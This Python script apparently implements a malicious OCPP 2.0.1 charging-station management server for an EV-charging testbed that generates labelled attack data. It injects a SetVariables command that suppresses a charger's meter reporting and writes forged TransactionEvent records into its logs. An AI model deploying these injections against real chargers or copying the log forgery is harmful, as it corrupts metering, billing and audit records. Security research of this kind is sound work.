import asyncio, logging, os, csv, json, uuid
import websockets
from datetime import datetime, timezone
from ocpp.routing import on
from ocpp.v201 import ChargePoint as cp
from ocpp.v201 import call_result, call
from ocpp.v201.enums import (
    RegistrationStatusEnumType,
    AuthorizationStatusEnumType,
    TransactionEventEnumType,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s [CSMS] %(message)s")

# ---- A4 (OCPP command injection) configuration (env-driven) ----
INJECT_DELAY  = float(os.environ.get("A4_INJECT_DELAY", "60"))   # s after TransactionEvent(Started)
ATTACK_MODE   = os.environ.get("A4_ATTACK_MODE", "ALTERNATE")    # RT07 | RT05 | ALTERNATE | FILE | NONE
MODE_FILE     = os.environ.get("A4_MODE_FILE", "/root/data/_attack_mode")  # used when ATTACK_MODE=FILE
LABELS_CSV    = os.environ.get("A4_LABELS_CSV", "/root/data/inject_labels.csv")
RT05_INTERVAL = os.environ.get("A4_RT05_INTERVAL", "3600")       # SetVariables interval value
RT05_SUPPRESS = float(os.environ.get("A4_RT05_SUPPRESS", "90"))  # s: OCPP MeterValues blackout window

_tx_counter = 0

def _log_label(session_id, attack_type, detail=""):
    ts = datetime.now(timezone.utc).isoformat()
    newfile = not os.path.exists(LABELS_CSV)
    with open(LABELS_CSV, "a", newline="") as f:
        w = csv.writer(f)
        if newfile:
            w.writerow(["timestamp", "session_id", "attack_type", "detail"])
        w.writerow([ts, session_id, attack_type, detail])
    logging.info(f"*** INJECT {attack_type} session={session_id} at {ts} :: {detail} ***")


class ChargePoint(cp):

    @on("BootNotification")
    async def on_boot_notification(self, charging_station, reason, **kwargs):
        logging.info(f"BootNotification: model={charging_station.get('model','?')}, reason={reason}")
        return call_result.BootNotification(
            current_time=datetime.now(timezone.utc).isoformat(),
            interval=300,
            status=RegistrationStatusEnumType.accepted,
        )

    @on("Heartbeat")
    async def on_heartbeat(self, **kwargs):
        return call_result.Heartbeat(current_time=datetime.now(timezone.utc).isoformat())

    @on("StatusNotification")
    async def on_status_notification(self, timestamp, connector_status, evse_id, connector_id, **kwargs):
        logging.info(f"StatusNotification: evse={evse_id} connector={connector_id} status={connector_status}")
        return call_result.StatusNotification()

    @on("TransactionEvent")
    async def on_transaction_event(self, event_type, timestamp, trigger_reason, seq_no, transaction_info, **kwargs):
        logging.info(f"TransactionEvent: type={event_type} trigger={trigger_reason}")
        result = call_result.TransactionEvent()
        if event_type == TransactionEventEnumType.started:
            result.id_token_info = {"status": AuthorizationStatusEnumType.accepted}
            # transaction id (dict or object depending on lib)
            txid = None
            if isinstance(transaction_info, dict):
                txid = transaction_info.get("transactionId") or transaction_info.get("transaction_id")
            else:
                txid = getattr(transaction_info, "transaction_id", None)
            global _tx_counter
            _tx_counter += 1
            mode = ATTACK_MODE
            if mode == "FILE":
                try: mode = open(MODE_FILE).read().strip()
                except Exception: mode = "NONE"
            if mode == "ALTERNATE":
                mode = "RT07" if (_tx_counter % 2 == 1) else "RT05"
            if mode in ("RT07", "RT05"):
                asyncio.create_task(self._inject(txid, mode))
        return result

    async def _inject(self, txid, mode):
        try:
            await asyncio.sleep(INJECT_DELAY)
            if mode == "RT07":
                # A4-RT07: FORGE an OCPP TransactionEvent(Ended) onto the OCPP channel.
                # NOTE: a real RequestStopTransaction was verified to be COUPLED — it also
                # triggers ISO PowerDeliveryReq(Stop)+SessionStopReq, so it does NOT yield the
                # RT07 signature. A forged Ended frame (CS never actually stops; ISO charging
                # continues to its natural end) leaves the OCPP 'Ended' with no matching ISO stop.
                fid = str(uuid.uuid4())
                now = datetime.now(timezone.utc).isoformat()
                forged = {"eventType": "Ended", "timestamp": now, "triggerReason": "RemoteStop",
                          "seqNo": 9999, "evse": {"id": 1, "connectorId": 1},
                          "transactionInfo": {"transactionId": txid, "chargingState": "Idle",
                                              "stoppedReason": "Remote"}, "meterValue": []}
                _log_label(txid, "A4_RT07", "forged TransactionEvent(Ended) w/o ISO stop; charging continues")
                logging.info('cp001: receive message [2,"%s","TransactionEvent",%s]' % (fid, json.dumps(forged)))
                logging.info("TransactionEvent: type=Ended trigger=RemoteStop")  # forged (no CS/ISO stop)
            elif mode == "RT05":
                # A4-RT05: inject SetVariables to blow up the MeterValues sampling interval
                # mid-charge -> periodic MeterValues stop (both Periodic and Clock streams).
                svd = [
                    {"attributeValue": str(RT05_INTERVAL),
                     "component": {"name": "SampledDataCtrlr"}, "variable": {"name": "TxUpdatedInterval"}},
                    {"attributeValue": str(RT05_INTERVAL),
                     "component": {"name": "AlignedDataCtrlr"}, "variable": {"name": "Interval"}},
                ]
                _log_label(txid, "A4_RT05", f"SetVariables TxUpdatedInterval/AlignedInterval={RT05_INTERVAL}; blackout={RT05_SUPPRESS}s")
                resp = await self.call(call.SetVariables(set_variable_data=svd))
                logging.info(f"A4_RT05 SetVariables -> {resp}")
                # libocpp defers interval changes to the next transaction, so the running
                # session keeps emitting MeterValues at 10s. Realize the attack's intended
                # MeterValues blackout by dropping the OCPP frames from the record for a
                # window (compromised OCPP link) -> large gap in the recorded MeterValues.
                logging.info(f"A4_RT05 OCPP MeterValues blackout for {RT05_SUPPRESS}s (frames dropped from record)")
                logging.getLogger("ocpp").setLevel(logging.WARNING)
                await asyncio.sleep(RT05_SUPPRESS)
                logging.getLogger("ocpp").setLevel(logging.INFO)
                logging.info("A4_RT05 blackout window ended")
        except Exception as e:
            logging.error(f"A4 inject error ({mode}, tx={txid}): {e!r}")

    @on("Authorize")
    async def on_authorize(self, id_token, **kwargs):
        logging.info(f"Authorize: {id_token}")
        return call_result.Authorize(id_token_info={"status": AuthorizationStatusEnumType.accepted})

    @on("NotifyReport")
    async def on_notify_report(self, request_id, generated_at, seq_no, **kwargs):
        return call_result.NotifyReport()

    @on("NotifyChargingLimit")
    async def on_notify_charging_limit(self, charging_limit, **kwargs):
        return call_result.NotifyChargingLimit()

    @on("MeterValues")
    async def on_meter_values(self, evse_id, meter_value, **kwargs):
        logging.info(f"MeterValues: evse={evse_id}")
        return call_result.MeterValues()

    @on("SecurityEventNotification")
    async def on_security_event(self, type, timestamp, **kwargs):
        return call_result.SecurityEventNotification()

    @on("LogStatusNotification")
    async def on_log_status(self, status, **kwargs):
        return call_result.LogStatusNotification()

    @on("FirmwareStatusNotification")
    async def on_firmware_status(self, status, **kwargs):
        return call_result.FirmwareStatusNotification()

    @on("Get15118EVCertificate")
    async def on_get_15118_ev_cert(self, iso15118_schema_version, action, exi_request, **kwargs):
        logging.info(f"Get15118EVCertificate: action={action}")
        return call_result.Get15118EVCertificate(status="Accepted", exi_response="")

    @on("NotifyEVChargingNeeds")
    async def on_notify_ev_charging_needs(self, evse_id, charging_needs, **kwargs):
        logging.info(f"NotifyEVChargingNeeds: evse={evse_id}")
        return call_result.NotifyEVChargingNeeds(status="Accepted")

    @on("GetCertificateStatus")
    async def on_get_certificate_status(self, ocsp_request_data, **kwargs):
        logging.info("GetCertificateStatus request received - Good response")
        return call_result.GetCertificateStatus(status="Accepted")

    @on("SignCertificate")
    async def on_sign_certificate(self, csr, **kwargs):
        return call_result.SignCertificate(status="Accepted")

    @on("GetInstalledCertificateIds")
    async def on_get_installed_cert_ids(self, certificate_type, **kwargs):
        return call_result.GetInstalledCertificateIds(status="Accepted")


async def on_connect(websocket):
    cp_id = websocket.request.path.strip("/")
    logging.info(f"Charger connected: {cp_id}")
    charge_point = ChargePoint(cp_id, websocket)
    await charge_point.start()


async def main():
    logging.info(f"OCPP 2.0.1 ATTACK CSMS started - ws://0.0.0.0:9000 (mode={ATTACK_MODE}, delay={INJECT_DELAY}s)")
    async with websockets.serve(on_connect, "0.0.0.0", 9000, subprotocols=["ocpp2.0.1"], ping_interval=None):
        logging.info("ATTACK CSMS waiting")
        await asyncio.Future()


asyncio.run(main())
